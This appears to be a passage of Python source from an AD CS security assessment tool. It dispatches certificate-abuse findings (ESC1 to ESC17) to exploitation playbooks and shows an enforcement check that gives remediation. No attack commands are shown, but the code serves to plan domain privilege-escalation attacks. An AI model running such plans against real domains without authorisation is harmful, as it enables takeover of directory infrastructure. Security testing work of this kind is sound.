               "plans). On its own it is not exploitable; retire schema v1 logon templates and require a specific agent "
               "application policy on issuance."],
    )


def _enforcement(f: Finding, env: PlanEnv) -> ExploitPlan:
    weakened = "weakened" in f.title.lower()
    if weakened:
        notes = ["No direct attack. A weakened KDC re-enables the whole weak-mapping family across the domain: the UPN "
                 "variants of ESC9/ESC10 and weak-ESC14 become live against this DC - run those plans. Fix: set "
                 "StrongCertificateBindingEnforcement = 2 on every DC after remediating weakly-mapped certificates."]
    else:
        notes = ["Baseline/context finding - there is no attack to run. Confirm the KDC and SCHANNEL registry values on "
                 "every DC; the enforcement posture is what grades the weak-mapping paths above."]
    return ExploitPlan(esc_id="ENFORCEMENT", headline="Enforcement baseline (no attack)", kind="none", notes=notes)


_BUILDERS = {
    "ESC1": _esc1, "ESC2": _esc2, "ESC3": _esc3, "ESC4": _esc4, "ESC5": _esc5,
    "ESC6": _esc6, "ESC7": _esc7, "ESC8": _esc8, "ESC9": _esc9, "ESC10": _esc10,
    "ESC11": _esc11, "ESC12": _esc12, "ESC13": _esc13, "ESC14": _esc14, "ESC15": _esc15,
    "ESC16": _esc16, "ESC17": _esc17,
}


def build_plan(finding: Finding, env: PlanEnv) -> ExploitPlan:
    """Return the exploitation playbook for a single finding. Always returns a plan;
    for findings with no attack (baseline, out-of-scope, non-exploitable surface) the
    returned plan has ``kind == 'none'`` and its notes say why."""
    esc = finding.esc_id
    if esc == "ENFORCEMENT":
        return _enforcement(finding, env)
    if esc == "ESC2/3-TARGET":
        return _esc23_target(finding, env)
    builder = _BUILDERS.get(esc)
    if builder is None:
        return ExploitPlan(
            esc_id=esc,
            headline="No automated path",
            kind="none",
            notes=["No clean automated command sequence for this finding - see its remediation and references."],
        )
    return builder(finding, env)
